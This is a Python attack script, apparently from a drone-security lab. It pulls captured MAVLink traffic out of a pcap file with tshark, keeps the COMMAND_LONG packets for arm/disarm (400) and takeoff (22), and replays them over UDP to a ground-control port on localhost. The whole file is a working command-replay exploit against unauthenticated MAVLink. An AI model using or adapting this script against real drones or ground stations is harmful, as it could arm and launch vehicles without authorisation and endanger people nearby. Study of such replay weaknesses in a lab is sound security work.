#!/usr/bin/env python3

import subprocess
import socket
import time
from pymavlink import mavutil

from pathlib import Path
PCAP = str(Path.home() / "replay_commands.pcap")
TARGET = ("127.0.0.1", 14561)

print("[*] Reading captured MAVLink traffic...")

result = subprocess.run(
    [
        "tshark",
        "-r", PCAP,
        "-Y", "udp.dstport == 14561",
        "-T", "fields",
        "-e", "udp.payload"
    ],
    capture_output=True,
    text=True,
    check=True
)

commands = []

for line in result.stdout.splitlines():
    if not line.strip():
        continue

    try:
        raw = bytes.fromhex(line.strip())
        parser = mavutil.mavlink.MAVLink(None)

        for byte in raw:
            msg = parser.parse_char(bytes([byte]))

            if msg and msg.get_type() == "COMMAND_LONG":
                if msg.command in (400, 22):
                    commands.append((msg.command, raw))
                break

    except Exception:
        pass

print(f"[*] Command packets found: {len(commands)}")

if not commands:
    print("[!] No commands found.")
    raise SystemExit(1)

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

for command_id, packet in commands:
    print(f"[+] Replaying MAVLink command {command_id}")
    sock.sendto(packet, TARGET)
    time.sleep(1)

sock.close()

print("[+] Replay complete.")
